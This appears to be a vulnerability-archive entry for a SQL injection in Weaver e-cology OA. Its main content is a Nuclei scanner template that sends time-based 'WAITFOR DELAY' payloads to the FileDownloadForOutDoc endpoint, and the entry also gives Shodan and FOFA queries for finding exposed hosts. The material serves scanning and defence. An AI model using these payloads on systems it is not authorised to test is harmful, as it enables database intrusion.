---
title: 'ecology-oa-file-sqli: E-cology FileDownloadForOutDocSQL - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: weaver
product: ecology-oa-file
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecology-oa-file-sqli.yaml
biupoc_url: https://poc.biu.life/ti/HLjMc6PFaBIomOFz2QHVCpCAbhYAOyie3EYT4zUo7h2uDEchSJsRy3t2jSzaNglIvABV8NY3ODD-TWx1_1R915EB5k1Gk3y9iQ2o7hKPvX-fsRbyBK2q
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/7896
- https://www.cnblogs.com/pursue-security/p/17677238.html
- https://zhuanlan.zhihu.com/p/643485663
- https://s4e.io/tools/weaver-ecology-filedownloadforoutdoc-sql-injection-scanner
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://github.com/zhaoyumi/WeaverExploit_All
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecology-oa-file-sqli.yaml
---

# ecology-oa-file-sqli: E-cology FileDownloadForOutDocSQL - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HLjMc6PFaBIomOFz2QHVCpCAbhYAOyie3EYT4zUo7h2uDEchSJsRy3t2jSzaNglIvABV8NY3ODD-TWx1_1R915EB5k1Gk3y9iQ2o7hKPvX-fsRbyBK2q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ecology-oa-file
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

e-cology did not effectively filter the user input, but directly spliced it into the SQL query statement, resulting in SQL injection vulnerabilities in the system

## PoC

```yaml
id: ecology-oa-file-sqli

info:
  name: E-cology FileDownloadForOutDocSQL - SQL Injection
  author: momika233
  severity: high
  description: |
    e-cology did not effectively filter the user input, but directly spliced it into the SQL query statement, resulting in SQL injection vulnerabilities in the system
  reference:
    - https://github.com/TgHook/Vulnerability-Wiki/blob/master/docs-base/docs/oa/%E6%B3%9B%E5%BE%AEOA%20e-cology%20FileDownloadForOutDoc%E5%89%8D%E5%8F%B0SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  classification:
    cpe: cpe:2.3:a:weaver:e-cology:*:*:*:*:*:*:*:*
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 2
    vendor: weaver
    product: e-cology
    shodan-query: ecology_JSessionid
    fofa-query: app="泛微-协同办公OA"
  tags: time-based-sqli,ecology,ecology-oa,sqli,vuln

http:
  - raw:
      - |
        @timeout: 15s
        POST /weaver/weaver.file.FileDownloadForOutDoc HTTP/1.1
        Host: {{Hostname}}

        isFromOutImg=1&fileid=%d+WAITFOR+DELAY+'0:0:7'
      - |
        @timeout: 35s
        POST /weaver/weaver.file.FileDownloadForOutDoc HTTP/1.1
        Host: {{Hostname}}

        isFromOutImg=1&fileid=%d+WAITFOR+DELAY+'0:0:15'

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'duration_1>=7 && status_code_1 == 200'
          - 'contains(header_1, "ecology_JSessionid=")'
          - 'duration_2>=15 && status_code_2 == 200'
          - 'contains(header_2, "ecology_JSessionid=")'
        condition: and
# digest: 4a0a00473045022100f9ab56e24c4d4ea569c9216d40805dafe1e3429ccb81b489017b16f35946e2de02207a55507112c49534aa3e01cf17c71c75b04cfbf54b58a42038af9502dd54cc4e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ecology-oa-file-sqli-e-cology-filedownloadforoutdocsql-sql-injection.yaml`](../../pocs/2025/2025_ecology-oa-file-sqli-e-cology-filedownloadforoutdocsql-sql-injection.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/7896
- https://www.cnblogs.com/pursue-security/p/17677238.html
- https://zhuanlan.zhihu.com/p/643485663
- https://s4e.io/tools/weaver-ecology-filedownloadforoutdoc-sql-injection-scanner
- https://vulncheck.com/advisories/fanwei-ecology-sql-injection
- https://github.com/zhaoyumi/WeaverExploit_All
- https://nvd.nist.gov/vuln/detail/CVE-2024-48072
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/ecology-oa-file-sqli.yaml
